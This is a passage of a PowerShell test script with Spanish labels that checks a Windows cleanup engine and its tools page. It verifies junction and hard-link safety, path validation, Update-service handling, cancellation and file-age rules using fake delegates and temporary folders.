    Check 'Limpieza: Analyze no entra en uniones' ($c.Bytes -eq 10 -and $c.Files -eq 1) ("$($c.Bytes) $($c.Files)")
    $sum = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::WindowsTemp), $noToken, $noProgress)
    Check 'Limpieza: la union no se sigue (la victima sigue intacta)' (Test-Path (Join-Path $victim 'keep.txt'))
    Check 'Limpieza: la union no se borra y cuenta como saltada' ((Test-Path $cgLink) -and $sum.FilesSkipped -ge 1 -and -not (Test-Path (Join-Path $jr 'x.tmp'))) ("$($sum.FilesSkipped)")

    # Nombres ClamGuard a cualquier profundidad
    $nr = Join-Path $cgBase 'names'
    New-CgFile (Join-Path $nr 'ClamGuardUpdate\pkg.bin') 10
    New-CgFile (Join-Path $nr 'clamguard-x.tmp') 10
    New-CgFile (Join-Path $nr 'sub\CLAMGUARDfoo.txt') 10
    New-CgFile (Join-Path $nr 'other.tmp') 10
    $roots = New-CgRoots; $roots.UserTemp.Add($nr)
    $eng = New-CgEngine $roots
    $c = Get-CgCat ($eng.Analyze($noToken)) $CK::UserTemp
    Check 'Limpieza: Analyze excluye nombres ClamGuard' ($c.Files -eq 1) ("$($c.Files)")
    $null = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::UserTemp), $noToken, $noProgress)
    Check 'Limpieza: ClamGuardUpdate y clamguard-x.tmp no se tocan' ((Test-Path (Join-Path $nr 'ClamGuardUpdate\pkg.bin')) -and (Test-Path (Join-Path $nr 'clamguard-x.tmp')) -and (Test-Path (Join-Path $nr 'sub\CLAMGUARDfoo.txt')))
    Check 'Limpieza: el resto de esa raiz se borra' (-not (Test-Path (Join-Path $nr 'other.tmp')))

    # Raiz bajo la carpeta de datos
    $dt = Join-Path $env:CLAMGUARD_DATA 'temp'
    New-CgFile (Join-Path $dt 'data-file.tmp') 10
    New-CgFile (Join-Path $dt 'sub\data2.tmp') 10
    $dataSentinel = Join-Path $env:CLAMGUARD_DATA 'cleanup-sentinel.tmp'
    New-CgFile $dataSentinel 10
    $roots = New-CgRoots; $roots.WindowsTemp.Add($dt); $roots.UserTemp.Add($env:CLAMGUARD_DATA + '\')
    $eng = New-CgEngine $roots
    $cats = $eng.Analyze($noToken)
    Check 'Limpieza: Analyze ignora la carpeta de datos' ((Get-CgCat $cats $CK::WindowsTemp).Files -eq 0 -and (Get-CgCat $cats $CK::UserTemp).Files -eq 0)
    $null = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::WindowsTemp, $CK::UserTemp), $noToken, $noProgress)
    Check 'Limpieza: CLAMGUARD_DATA\temp no se toca' ((Test-Path (Join-Path $dt 'data-file.tmp')) -and (Test-Path (Join-Path $dt 'sub\data2.tmp')) -and (Test-Path $dataSentinel))

    # Papelera y servicio de Update con delegados falsos
    $ur = Join-Path $cgBase 'upd'
    New-CgFile (Join-Path $ur 'pkg.cab') 70
    $roots = New-CgRoots; $roots.UpdateCache.Add($ur)
    $eng = New-CgEngine $roots
    $script:cgCalls = New-Object System.Collections.ArrayList
    $eng.EmptyRecycleBin = [Func[bool]]{ [void]$script:cgCalls.Add('empty'); $true }
    $eng.RecycleBinSize = [Func[long]]{ [long]500 }
    $eng.StopUpdateService = [Func[bool]]{ [void]$script:cgCalls.Add('stop:' + (Test-Path (Join-Path $ur 'pkg.cab'))); $true }
    $eng.StartUpdateService = [Action]{ [void]$script:cgCalls.Add('start:' + (Test-Path (Join-Path $ur 'pkg.cab'))) }
    $sum = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::UpdateCache), $noToken, $noProgress)
    Check 'Limpieza: se detiene Update antes de borrar y se arranca despues' (($script:cgCalls -join ',') -eq 'stop:True,start:False') ($script:cgCalls -join ',')
    Check 'Limpieza: sin papelera seleccionada no se vacia' (-not ($script:cgCalls -contains 'empty'))
    New-CgFile (Join-Path $ur 'pkg2.cab') 70
    $script:cgCalls.Clear()
    $eng.StopUpdateService = [Func[bool]]{ [void]$script:cgCalls.Add('stop'); $false }
    $eng.StartUpdateService = [Action]{ [void]$script:cgCalls.Add('start') }
    $sum = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::UpdateCache, $CK::RecycleBin), $noToken, $noProgress)
    Check 'Limpieza: si Update no estaba en marcha no se arranca' (($script:cgCalls -contains 'stop') -and -not ($script:cgCalls -contains 'start')) ($script:cgCalls -join ',')
    Check 'Limpieza: papelera vaciada con EmptyRecycleBin y suma su tamano' (($script:cgCalls -contains 'empty') -and $sum.BytesFreed -eq 570) ("$($sum.BytesFreed) " + ($script:cgCalls -join ','))
    $script:cgCalls.Clear()
    $sum = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::WindowsTemp), $noToken, $noProgress)
    Check 'Limpieza: sin cache de Update seleccionada no se toca el servicio' ($script:cgCalls.Count -eq 0) ($script:cgCalls -join ',')

    # Cancelacion a mitad
    $cr = Join-Path $cgBase 'cancel'
    for ($i = 0; $i -lt 10; $i++) { New-CgFile (Join-Path $cr ("f$i.tmp")) 10 }
    $roots = New-CgRoots; $roots.WindowsTemp.Add($cr); $roots.UpdateCache.Add($ur)
    $eng = New-CgEngine $roots
    $script:cgCalls.Clear()
    $eng.StopUpdateService = [Func[bool]]{ [void]$script:cgCalls.Add('stop'); $true }
    $eng.StartUpdateService = [Action]{ [void]$script:cgCalls.Add('start') }
    $script:cgCts = New-Object Threading.CancellationTokenSource
    $script:cgProgress = 0
    $cancelProgress = [Action[string]]{ param($s) $script:cgProgress++; if ($script:cgProgress -eq 3) { $script:cgCts.Cancel() } }
    $sum = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::WindowsTemp, $CK::UpdateCache), $script:cgCts.Token, $cancelProgress)
    $left = @(Get-ChildItem $cr -File).Count
    Check 'Limpieza: token cancelado a mitad => Canceled' ($sum.Canceled -and $left -ge 1 -and $left -lt 10) ("$($sum.Canceled) quedan $left")
    Check 'Limpieza: tras cancelar no se detiene el servicio de una categoria pendiente' ($script:cgCalls.Count -eq 0) ($script:cgCalls -join ',')
    $script:cgCts.Dispose()
    $pre = New-Object Threading.CancellationTokenSource; $pre.Cancel()
    $threw = $false
    try { $null = $eng.Analyze($pre.Token) } catch { $threw = $true }
    Check 'Limpieza: Analyze con token cancelado lanza' $threw
    $pre.Dispose()

    # Raiz cuya carpeta superior es una union que apunta a una victima
    $victim2 = Join-Path $cgBase 'victim2'
    New-CgFile (Join-Path $victim2 'temp\v.txt') 10
    New-CgFile (Join-Path $victim2 'temp\sub\w.txt') 10
    $cgLink2 = Join-Path $cgBase 'jparent'
    New-Junction $cgLink2 $victim2
    $roots = New-CgRoots; $roots.WindowsTemp.Add((Join-Path $cgLink2 'temp'))
    $eng = New-CgEngine $roots
    $c = Get-CgCat ($eng.Analyze($noToken)) $CK::WindowsTemp
    Check 'Limpieza: raiz bajo una union superior, Analyze = 0' ($c.Files -eq 0 -and $c.Bytes -eq 0) ("$($c.Files) $($c.Bytes)")
    $sum = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::WindowsTemp), $noToken, $noProgress)
    Check 'Limpieza: raiz bajo una union superior no se limpia' ((Test-Path (Join-Path $victim2 'temp\v.txt')) -and (Test-Path (Join-Path $victim2 'temp\sub\w.txt')) -and $sum.FilesDeleted -eq 0 -and $sum.RootsSkipped -ge 1) ("$($sum.FilesDeleted) $($sum.RootsSkipped)")

    # Enlaces fisicos: el de solo lectura no se modifica; el normal solo pierde el nombre
    $victim3 = Join-Path $cgBase 'victim3'; $hl = Join-Path $cgBase 'hlroot'
    New-CgFile (Join-Path $victim3 'orig-ro.tmp') 33
    New-CgFile (Join-Path $victim3 'orig-rw.tmp') 44
    New-Item -ItemType Directory -Path $hl | Out-Null
    cmd /c mklink /H "$(Join-Path $hl 'link-ro.tmp')" "$(Join-Path $victim3 'orig-ro.tmp')" | Out-Null
    cmd /c mklink /H "$(Join-Path $hl 'link-rw.tmp')" "$(Join-Path $victim3 'orig-rw.tmp')" | Out-Null
    if ((Test-Path (Join-Path $hl 'link-ro.tmp')) -and (Test-Path (Join-Path $hl 'link-rw.tmp'))) {
        [IO.File]::SetAttributes((Join-Path $victim3 'orig-ro.tmp'), [IO.FileAttributes]::ReadOnly)
        $roots = New-CgRoots; $roots.UserTemp.Add($hl)
        $sum = (New-CgEngine $roots).Clean([ClamGuard.CleanupKind[]]@($CK::UserTemp), $noToken, $noProgress)
        $roAttr = [IO.File]::GetAttributes((Join-Path $victim3 'orig-ro.tmp'))
        Check 'Limpieza: enlace fisico de solo lectura se salta sin cambiar atributos' ((Test-Path (Join-Path $hl 'link-ro.tmp')) -and ($roAttr -band [IO.FileAttributes]::ReadOnly) -and $sum.FilesSkipped -ge 1) ("$roAttr $($sum.FilesSkipped)")
        Check 'Limpieza: enlace fisico normal: se quita el nombre, el original sigue' (-not (Test-Path (Join-Path $hl 'link-rw.tmp')) -and (Get-Item (Join-Path $victim3 'orig-rw.tmp')).Length -eq 44)
        Check 'Limpieza: quitar un enlace fisico no cuenta como espacio liberado' ($sum.BytesFreed -eq 0) "$($sum.BytesFreed)"
        [IO.File]::SetAttributes((Join-Path $victim3 'orig-ro.tmp'), [IO.FileAttributes]::Normal)
    } else {
        Check 'Limpieza: mklink /H disponible' $false
    }

    # Servicio que no se detiene y raices de Update inexistentes
    $ur2 = Join-Path $cgBase 'upd2'
    New-CgFile (Join-Path $ur2 'pkg.cab') 70
    $roots = New-CgRoots; $roots.UpdateCache.Add($ur2)
    $eng = New-CgEngine $roots
    $script:cgCalls.Clear()
    $eng.StopUpdateService = [Func[bool]]{ [void]$script:cgCalls.Add('stop'); throw 'no se detuvo' }
    $eng.StartUpdateService = [Action]{ [void]$script:cgCalls.Add('start') }
    $sum = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::UpdateCache), $noToken, $noProgress)
    Check 'Limpieza: si Update no se detiene, su cache no se toca ni se arranca' ((Test-Path (Join-Path $ur2 'pkg.cab')) -and (($script:cgCalls -join ',') -eq 'stop')) ($script:cgCalls -join ',')
    $roots = New-CgRoots; $roots.UpdateCache.Add((Join-Path $cgBase 'no-existe\Download'))
    $eng = New-CgEngine $roots
    $script:cgCalls.Clear()
    $eng.StopUpdateService = [Func[bool]]{ [void]$script:cgCalls.Add('stop'); $true }
    $eng.StartUpdateService = [Action]{ [void]$script:cgCalls.Add('start') }
    $null = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::UpdateCache), $noToken, $noProgress)
    Check 'Limpieza: sin raices utiles de Update no se toca el servicio' ($script:cgCalls.Count -eq 0) ($script:cgCalls -join ',')

    # Carpetas de solo lectura: vacias (o vaciadas) se borran igual.
    $rd = Join-Path $cgBase 'rodirs'
    New-Item -ItemType Directory -Path (Join-Path $rd 'empty-ro') -Force | Out-Null
    New-CgFile (Join-Path $rd 'full-ro\x.tmp') 10
    foreach ($n in @('empty-ro', 'full-ro')) { (Get-Item (Join-Path $rd $n)).Attributes = 'Directory, ReadOnly' }
    $roots = New-CgRoots; $roots.UserTemp.Add($rd)
    $null = (New-CgEngine $roots).Clean([ClamGuard.CleanupKind[]]@($CK::UserTemp), $noToken, $noProgress)
    Check 'Limpieza: carpetas de solo lectura vacias se borran' (-not (Test-Path (Join-Path $rd 'empty-ro')) -and -not (Test-Path (Join-Path $rd 'full-ro')) -and (Test-Path $rd)) (@(Get-ChildItem $rd -Force | ForEach-Object { $_.Name }) -join ',')

    # Mientras se recorre, ni la raiz ni la carpeta en curso se pueden renombrar.
    $rn = Join-Path $cgBase 'renroot'
    New-CgFile (Join-Path $rn 'sub\a.tmp') 10
    New-CgFile (Join-Path $rn 'sub\b.tmp') 10
    $script:cgRename = New-Object System.Collections.ArrayList
    $renameProgress = [Action[string]]{ param($s)
        # El primer aviso es el titulo de la categoria (aun no hay nada abierto).
        if ($script:cgRename.Count -gt 0 -or -not $s.Contains('\')) { return }
        foreach ($pair in @(@((Join-Path $rn 'sub'), (Join-Path $rn 'sub-moved')), @($rn, ($rn + '-moved')))) {
            try { [IO.Directory]::Move($pair[0], $pair[1]); [void]$script:cgRename.Add('movida'); [IO.Directory]::Move($pair[1], $pair[0]) } catch { [void]$script:cgRename.Add('bloqueada') }
        }
    }
    $roots = New-CgRoots; $roots.UserTemp.Add($rn)
    $null = (New-CgEngine $roots).Clean([ClamGuard.CleanupKind[]]@($CK::UserTemp), $noToken, $renameProgress)
    Check 'Limpieza: la raiz y la carpeta en curso no se pueden renombrar mientras se recorren' ((($script:cgRename -join ',') -eq 'bloqueada,bloqueada') -and -not (Test-Path (Join-Path $rn 'sub'))) ($script:cgRename -join ',')

    # El motor dice cuando esta en el paso de la cache de Update (parar, borrar, arrancar).
    $uf = Join-Path $cgBase 'updflag'
    New-CgFile (Join-Path $uf 'pkg.cab') 10
    $roots = New-CgRoots; $roots.UpdateCache.Add($uf); $roots.WindowsTemp.Add($wt)
    $script:cgFlagEng = New-CgEngine $roots
    $script:cgCalls.Clear()
    $script:cgFlagEng.StopUpdateService = [Func[bool]]{ [void]$script:cgCalls.Add('stop:' + $script:cgFlagEng.InUpdateServiceStep); $true }
    $script:cgFlagEng.StartUpdateService = [Action]{ [void]$script:cgCalls.Add('start:' + $script:cgFlagEng.InUpdateServiceStep) }
    $flagProgress = [Action[string]]{ param($s) [void]$script:cgCalls.Add('p:' + $script:cgFlagEng.InUpdateServiceStep) }
    $null = $script:cgFlagEng.Clean([ClamGuard.CleanupKind[]]@($CK::WindowsTemp, $CK::UpdateCache), $noToken, $flagProgress)
    $cgFlagSeq = $script:cgCalls -join ','
    Check 'Limpieza: InUpdateServiceStep solo durante el paso de la cache de Update' ($cgFlagSeq.StartsWith('p:False') -and $cgFlagSeq.Contains('stop:True') -and $cgFlagSeq.Contains('start:True') -and -not $script:cgFlagEng.InUpdateServiceStep) $cgFlagSeq
    $wu = [ClamGuard.ToolsPage]::CleanupExitWait($true, $false); $wn = [ClamGuard.ToolsPage]::CleanupExitWait($false, $false)
    $ws = [ClamGuard.ToolsPage]::CleanupExitWait($true, $true)
    Check 'Limpieza: al salir se espera lo que tarda Update solo en su paso, poco si no y casi nada al apagar' ($wu -ge [ClamGuard.CleanupEngine]::UpdateServiceWorstCase -and $wu.TotalSeconds -ge 60 -and $wn.TotalSeconds -le 5 -and $ws.TotalSeconds -le 3) "$wu $wn $ws"

    # Temporales recientes (ultimas 24 h): se conservan archivos y carpetas; las miniaturas no tienen limite.
    $agEng = New-Object ClamGuard.CleanupEngine -ArgumentList (,(New-CgRoots))
    Check 'Limpieza: edad minima por defecto 24 h' ($agEng.MinimumAge -eq [TimeSpan]::FromHours(24)) "$($agEng.MinimumAge)"
    $ag = Join-Path $cgBase 'age'; $agTh = Join-Path $cgBase 'agethumbs'
    $agOld = [DateTime]::UtcNow.AddDays(-3)
    New-CgFile (Join-Path $ag 'old.tmp') 10
    New-CgFile (Join-Path $ag 'new.tmp') 20
    New-CgFile (Join-Path $ag 'newcreated.tmp') 25
    New-CgFile (Join-Path $ag 'oldsub\o.tmp') 30
    New-CgFile (Join-Path $ag 'newsub\n.tmp') 40
    New-CgFile (Join-Path $agTh 'thumbcache_1.db') 7
    foreach ($f in @('old.tmp', 'oldsub\o.tmp', 'newsub\n.tmp')) { [IO.File]::SetCreationTimeUtc((Join-Path $ag $f), $agOld); [IO.File]::SetLastWriteTimeUtc((Join-Path $ag $f), $agOld) }
    [IO.File]::SetLastWriteTimeUtc((Join-Path $ag 'newcreated.tmp'), $agOld)
    [IO.Directory]::SetCreationTimeUtc((Join-Path $ag 'oldsub'), $agOld); [IO.Directory]::SetLastWriteTimeUtc((Join-Path $ag 'oldsub'), $agOld)
    $roots = New-CgRoots; $roots.UserTemp.Add($ag); $roots.Thumbnails.Add($agTh)
    $eng = New-CgEngine $roots
    $eng.MinimumAge = [TimeSpan]::FromHours(24)
    $c = Get-CgCat ($eng.Analyze($noToken)) $CK::UserTemp
    Check 'Limpieza: Analyze no cuenta temporales recientes' ($c.Files -eq 2 -and $c.Bytes -eq 40) ("$($c.Files) $($c.Bytes)")
    $sum = $eng.Clean([ClamGuard.CleanupKind[]]@($CK::UserTemp, $CK::Thumbnails), $noToken, $noProgress)
    Check 'Limpieza: los temporales de las ultimas 24 h se conservan' ((Test-Path (Join-Path $ag 'new.tmp')) -and (Test-Path (Join-Path $ag 'newcreated.tmp')) -and (Test-Path (Join-Path $ag 'newsub\n.tmp')) -and -not (Test-Path (Join-Path $ag 'old.tmp')) -and -not (Test-Path (Join-Path $ag 'oldsub')) -and $sum.FilesRecent -eq 3 -and $sum.FilesDeleted -eq 3 -and $sum.FilesSkipped -eq 0) ("borrados=$($sum.FilesDeleted) recientes=$($sum.FilesRecent) saltados=$($sum.FilesSkipped)")
    Check 'Limpieza: las miniaturas recientes se borran (sin edad minima)' (-not (Test-Path (Join-Path $agTh 'thumbcache_1.db')))
    $sum.FilesSkipped = 0; $sum.RootsSkipped = 0
    Check 'Limpieza: el resultado dice que se conservaron los recientes' ([ClamGuard.ToolsPage]::CleanupResultText($sum).Contains((Es 'Se conservaron los archivos de las {u}ltimas 24 horas.'))) ([ClamGuard.ToolsPage]::CleanupResultText($sum))

    # Comprobaciones puras: ruta real dentro de la raiz y raices aceptables
    $CE = [ClamGuard.CleanupEngine]
    Check 'IsPathUnder: \\?\C:\a\b\c dentro de C:\a\b' ($CE::IsPathUnder('\\?\C:\a\b\c', 'C:\a\b'))
    Check 'IsPathUnder: mayusculas indiferentes' ($CE::IsPathUnder('C:\A\B\x', '\\?\c:\a\b'))
    Check 'IsPathUnder: C:\a\bc no esta dentro de C:\a\b' (-not $CE::IsPathUnder('C:\a\bc', 'C:\a\b'))
    Check 'IsPathUnder: la propia raiz no cuenta' (-not $CE::IsPathUnder('C:\a\b\', 'C:\a\b'))
    Check 'IsPathUnder: UNC nunca' (-not $CE::IsPathUnder('\\?\UNC\srv\s\a\b\x', 'C:\a\b'))
    Check 'IsPathUnder: otra unidad no' (-not $CE::IsPathUnder('D:\a\b\x', 'C:\a\b'))
    Check 'IsPathUnder: System32 no esta dentro de un temporal' (-not $CE::IsPathUnder('\\?\C:\Windows\System32\x.dll', 'C:\Users\u\AppData\Local\Temp'))
    Check 'AcceptableRootPath: rechaza raiz de unidad, una sola carpeta, UNC y \\?\' (
        $null -eq $CE::AcceptableRootPath('C:\') -and $null -eq $CE::AcceptableRootPath('C:\Temp') -and
        $null -eq $CE::AcceptableRootPath('\\srv\share\a\b') -and $null -eq $CE::AcceptableRootPath('\\?\C:\a\b') -and
        $null -eq $CE::AcceptableRootPath('C:') -and $null -eq $CE::AcceptableRootPath('C:Windows\Temp') -and
        $null -eq $CE::AcceptableRootPath('Windows\Temp') -and $null -eq $CE::AcceptableRootPath(''))
    Check 'AcceptableRootPath: acepta C:\Windows\Temp' ($CE::AcceptableRootPath('C:\Windows\Temp\') -eq 'C:\Windows\Temp')

    # ProfileList con datos falsos (sin registro real)
    $pl = New-Object 'System.Collections.Generic.Dictionary[string,string]'
    $pl['S-1-5-18'] = '%systemroot%\system32\config\systemprofile'
    $pl['S-1-5-19'] = 'C:\Windows\ServiceProfiles\LocalService'
    $pl['S-1-5-20'] = 'C:\Windows\ServiceProfiles\NetworkService'
    $pl['S-1-5-21-1-1001'] = '%SystemDrive%\Users\alice'
    $pl['S-1-5-21-1-1001.bak'] = 'C:\Users\alice'
    $pl['S-1-5-21-1-1002'] = 'C:\Users\Default'
    $pl['S-1-5-21-1-1003'] = '\\srv\profiles\bob'
    $pl['S-1-5-21-1-1004'] = 'D:\Profiles\carol'
    $pl['S-1-5-21-1-1005'] = 'C:\Users\Public'
    $pl['NoEsSid'] = 'C:\Users\x'
    $parsed = @([ClamGuard.CleanupRoots]::ParseProfileList($pl, '%SystemDrive%\Users\Default', 'C:\Users\Public'))
    $expectedProfiles = @(($env:SystemDrive + '\Users\alice'), 'D:\Profiles\carol')
    Check 'ParseProfileList: sin servicios, Default, Public, red ni duplicados; expande variables' ((($parsed | Sort-Object) -join ';') -eq (($expectedProfiles | Sort-Object) -join ';')) ($parsed -join ';')

    # Rutas reales: solo se consultan, nunca se limpian
    $real = [ClamGuard.CleanupRoots]::ForThisComputer()
    Check 'ForThisComputer: temporales de Windows' ($real.WindowsTemp -contains (Join-Path $env:WINDIR 'Temp')) ($real.WindowsTemp -join ';')
    Check 'ForThisComputer: temporales de usuarios sin Default ni Public' ($real.UserTemp.Count -ge 1 -and @($real.UserTemp | Where-Object { $_ -match '\\Users\\(Default|Public|All Users)\\' }).Count -eq 0) ($real.UserTemp -join ';')
    Check 'ForThisComputer: cache de Update, miniaturas e informes' (($real.UpdateCache -contains (Join-Path $env:WINDIR 'SoftwareDistribution\Download')) -and $real.Thumbnails.Count -eq 1 -and $real.ErrorReports.Count -eq 2) (($real.Thumbnails -join ';') + ' | ' + ($real.ErrorReports -join ';'))
} finally {
    if ($cgLocked) { $cgLocked.Dispose() }
    if ($cgLink -and (Test-Path $cgLink)) { [System.IO.Directory]::Delete($cgLink) }
    if ($cgLink2 -and (Test-Path $cgLink2)) { [System.IO.Directory]::Delete($cgLink2) }
    $v3ro = Join-Path $cgBase 'victim3\orig-ro.tmp'
    if (Test-Path $v3ro) { [IO.File]::SetAttributes($v3ro, [IO.FileAttributes]::Normal) }
    Remove-Item -Recurse -Force $cgBase -ErrorAction SilentlyContinue
}

Section 'Interfaz: pagina Herramientas'
Add-Type -ReferencedAssemblies $refDll -TypeDefinition @"
using System;
using System.Text;
using System.Threading;
public class CgFakeToolRunner : ClamGuard.IToolRunner
{
    public int Calls;
    // Lineas antes de la espera, espera (Gate o cancelacion) y lineas despues.
    public string[] Lines = new string[0];
    public string[] LinesAfter = new string[0];
    public string Output = string.Empty;
    public int ExitCode;
    public ManualResetEvent Gate;
    public volatile bool Started;
    public volatile bool SawCancel;
    public volatile bool Done;
    public bool TimedOut;
    public string LastExe;
    public string LastArguments;
    public Encoding LastEncoding;
    public int LastTimeout;
    public System.Collections.Generic.List<string> History = new System.Collections.Generic.List<string>();
    public ClamGuard.ProcessResult Run(string exe, string arguments, Encoding outputEncoding, int timeoutMs,
        CancellationToken token, Action<string> onLine)
    {
        Interlocked.Increment(ref Calls);
        LastExe = exe; LastArguments = arguments; LastEncoding = outputEncoding; LastTimeout = timeoutMs;
        lock (History) { History.Add(System.IO.Path.GetFileName(exe) + " " + arguments); }
        SawCancel = false;
        Started = true;
        foreach (string line in Lines) { if (onLine != null) onLine(line); }
        ManualResetEvent gate = Gate;
        if (gate != null) WaitHandle.WaitAny(new WaitHandle[] { gate, token.WaitHandle }, 30000);
        if (!token.IsCancellationRequested)
        {
            foreach (string line in LinesAfter) { if (onLine != null) onLine(line); }
        }
        ClamGuard.ProcessResult r = new ClamGuard.ProcessResult();
        r.ExitCode = ExitCode;
        r.Output = Output;
        r.Canceled = token.IsCancellationRequested;
        r.TimedOut = TimedOut;
        SawCancel = r.Canceled;
        Done = true;
        return r;
    }
}
public static class CgFakeCleanup
{
    public static long BinSize;
    public static int BinEmptied;
    public static int Created;
    public static ClamGuard.CleanupEngine Engine(ClamGuard.CleanupRoots roots)
    {
        Interlocked.Increment(ref Created);
        ClamGuard.CleanupEngine e = new ClamGuard.CleanupEngine(roots);
        e.RecycleBinSize = delegate { return BinSize; };
        e.EmptyRecycleBin = delegate { Interlocked.Increment(ref BinEmptied); return true; };
        e.StopUpdateService = delegate { return false; };
        e.StartUpdateService = delegate { };
        e.MinimumAge = TimeSpan.Zero;
        return e;
    }
    public static Func<ClamGuard.CleanupEngine> Factory(ClamGuard.CleanupRoots roots)
    {
        return delegate { return Engine(roots); };
    }
}
"@
function Wait-ToolsIdle($page) {
    $w = [Diagnostics.Stopwatch]::StartNew()
    while (($page.ToolRunning -or $page.ActionRunning) -and $w.ElapsedMilliseconds -lt 60000) { [System.Windows.Forms.Application]::DoEvents(); Start-Sleep -Milliseconds 20 }
}
function Get-TpRow($page, $kind) { return @($page.CleanupList.Items | Where-Object { $_.Tag.Kind -eq $kind })[0] }
$CKt = [ClamGuard.CleanupKind]
$tpYes = [System.Windows.Forms.DialogResult]::Yes
$tpNo = [System.Windows.Forms.DialogResult]::No
$script:tpAsks = New-Object System.Collections.ArrayList
$script:tpAnswer = $tpNo
$tpAsk = { param($t, $c, $b, $i) [void]$script:tpAsks.Add([string]$t); if ($b -eq [System.Windows.Forms.MessageBoxButtons]::YesNo) { $script:tpAnswer } else { [System.Windows.Forms.DialogResult]::OK } }
$tpBase = Join-Path $env:TEMP ('ClamGuardTest-toolspage-' + [Guid]::NewGuid().ToString('N'))
$tpForm = $null
Remove-Item ([ClamGuard.AppPaths]::ToolResultsFile) -Force -ErrorAction SilentlyContinue
try {
    New-Item -ItemType Directory -Path $tpBase | Out-Null
    $tpWt = Join-Path $tpBase 'wintemp'; $tpUt = Join-Path $tpBase 'user1'; $tpUc = Join-Path $tpBase 'update'
    $tpTh = Join-Path $tpBase 'thumbs'; $tpEr = Join-Path $tpBase 'wer'
    New-CgFile (Join-Path $tpWt 'a.tmp') 1000
    New-CgFile (Join-Path $tpWt 'b.tmp') 2000
    New-CgFile (Join-Path $tpUt 'c.tmp') 500
    New-CgFile (Join-Path $tpUc 'd.bin') 300
    New-Item -ItemType Directory -Path $tpTh | Out-Null
    New-CgFile (Join-Path $tpEr 'e.wer') 100
    $tpRoots = New-CgRoots
    $tpRoots.WindowsTemp.Add($tpWt); $tpRoots.UserTemp.Add($tpUt); $tpRoots.UpdateCache.Add($tpUc)
    $tpRoots.Thumbnails.Add($tpTh); $tpRoots.ErrorReports.Add($tpEr)
    [CgFakeCleanup]::BinSize = 4096
    [CgFakeCleanup]::BinEmptied = 0
    [CgFakeCleanup]::Created = 0
    $tpRunner = New-Object CgFakeToolRunner

    $tpForm = New-Object System.Windows.Forms.Form
    $tpForm.ClientSize = New-Object System.Drawing.Size 1000, 760
    $tp = New-Object ClamGuard.ToolsPage -ArgumentList $tpRunner, ([CgFakeCleanup]::Factory($tpRoots))
    $tp.Dock = [System.Windows.Forms.DockStyle]::Fill
    $tpForm.Controls.Add($tp)
    foreach ($c in (Get-Descendants $tp)) { $null = $c.Handle }
    $tp.Ask = $tpAsk
    $tp.OnPageShown()
    $tpCols = @($tp.CleanupList.Columns | ForEach-Object { $_.Text })
    Check 'Herramientas: pagina con titulo, resumen y lista con casillas' ($tp -is [ClamGuard.PageBase] -and $tp.Title -eq 'Herramientas' -and -not $tp.HostScrolls -and $tp.Summary -is [ClamGuard.SummaryCard] -and $tp.Summary.Title -eq 'Herramientas de Windows' -and $tp.CleanupList -is [ClamGuard.StyledListView] -and $tp.CleanupList.CheckBoxes -and $tp.CleanupList.EmptyText.Length -gt 0 -and $tp.Runner -eq $tpRunner) "titulo=$($tp.Title)"
    Check 'Herramientas: columnas de la limpieza' ($tpCols.Count -eq 4 -and $tpCols[0] -eq (Es 'Categor{i}a') -and $tpCols[2] -eq 'Archivos' -and $tpCols[3] -eq (Es 'Tama{n}o')) ($tpCols -join ',')
    Check 'Herramientas: sin limpiezas el resumen lo dice y esta Listo' ($tp.Summary.Detail.Contains((Es 'A{u}n no se ha hecho ninguna limpieza')) -and $tp.Summary.Pill.Text -eq 'Listo') "detalle=$($tp.Summary.Detail) pill=$($tp.Summary.Pill.Text)"
    Check 'Herramientas: antes de analizar no se limpia' ((-not $tp.CleanButton.Enabled) -and $tp.AnalyzeButton.Enabled -and -not (Test-OwnVisible $tp.CancelButton) -and $tp.CleanupList.Items.Count -eq 0 -and [CgFakeCleanup]::Created -eq 0)
    Check 'Herramientas: sin herramienta en marcha no hay nada que cancelar' ((-not $tp.ToolRunning) -and -not $tp.CanCancelAction -and -not $tp.CancelAction() -and -not $tp.BlocksExit -and $tp.SafeToRestart)

    # Analizar: en segundo plano, sin ocupar la aplicacion.
    $script:tpRun = New-Object System.Collections.ArrayList
    $tp.ActionRunningHandler = [Action[bool, string]]{ param($r, $s) [void]$script:tpRun.Add($r) }
    Set-UiContext
    $onClick.Invoke($tp.AnalyzeButton, @([EventArgs]::Empty))
    $tpWorking = ([string][char]0x2026)
    Check 'Herramientas: Analizar trabaja sin ocupar la aplicacion' ($tp.ToolRunning -and $tp.IsAnalyzing -and -not $tp.ActionRunning -and $script:tpRun.Count -eq 0 -and $tp.Summary.Pill.Text -eq ('Trabajando' + $tpWorking) -and -not $tp.AnalyzeButton.Enabled -and -not $tp.CleanButton.Enabled -and (Test-OwnVisible $tp.CancelButton) -and $tp.CanCancelAction -and -not $tp.BlocksExit -and -not $tp.SafeToRestart) "pill=$($tp.Summary.Pill.Text)"
    Wait-ToolsIdle $tp
    $rowWt = Get-TpRow $tp $CKt::WindowsTemp
    $rowBin = Get-TpRow $tp $CKt::RecycleBin
    Check 'Herramientas: Analizar llena la lista' ((-not $tp.ToolRunning) -and $tp.CleanupList.Items.Count -eq 6 -and $rowWt -ne $null -and $rowWt.Text -eq 'Temporales de Windows' -and $rowWt.SubItems[2].Text -eq '2' -and $rowWt.SubItems[3].Text -eq [ClamGuard.ClamAv]::FormatBytes(3000) -and $rowBin.SubItems[3].Text -eq [ClamGuard.ClamAv]::FormatBytes(4096)) ("filas=$($tp.CleanupList.Items.Count) " + ($(if ($rowWt) { $rowWt.SubItems[3].Text } else { '-' })))
    $tpChecked = @($tp.CleanupList.Items | Where-Object { $_.Checked } | ForEach-Object { $_.Tag.Kind })
    Check 'Herramientas: todo marcado salvo la papelera' ($tpChecked.Count -eq 5 -and -not $rowBin.Checked) ($tpChecked -join ',')
    Check 'Herramientas: tras analizar se puede limpiar y el resumen sigue Listo' ($tp.CleanButton.Enabled -and $tp.AnalyzeButton.Enabled -and -not (Test-OwnVisible $tp.CancelButton) -and $tp.Summary.Pill.Text -eq 'Listo' -and $tpRunner.Calls -eq 0)

    # Limpiar con No: no se borra nada.
